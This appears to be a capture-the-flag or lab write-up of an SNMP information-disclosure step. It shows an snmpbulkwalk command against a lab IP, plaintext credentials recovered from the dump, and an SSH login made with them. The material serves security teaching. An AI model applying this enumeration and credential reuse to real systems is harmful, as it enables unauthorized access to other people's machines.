---
icon: circle-nodes
---

# SNMP - Information Disclosure (cron job)

## Port 161 - SNMP

{% embed url="https://book.hacktricks.xyz/network-services-pentesting/pentesting-snmp" %}

**SNMP Enumeration**

To examine the exposed SNMP service, use the following command:

```bash
snmpbulkwalk -c public -v2c 10.10.11.136 > snmpcontent.txt
```

* By analyzing the contents of `snmpcontent.txt`, sensitive information was found, including valid credentials:
  * **User**: `daniel`
  * **Password**: `HotelBabylon23`

<figure><img src="../../.gitbook/assets/image (2540).png" alt=""><figcaption></figcaption></figure>

With the retrieved information, we established an SSH connection to the target machine:

```bash
ssh daniel@10.10.11.136
```

<figure><img src="../../.gitbook/assets/image (2541).png" alt=""><figcaption></figcaption></figure>
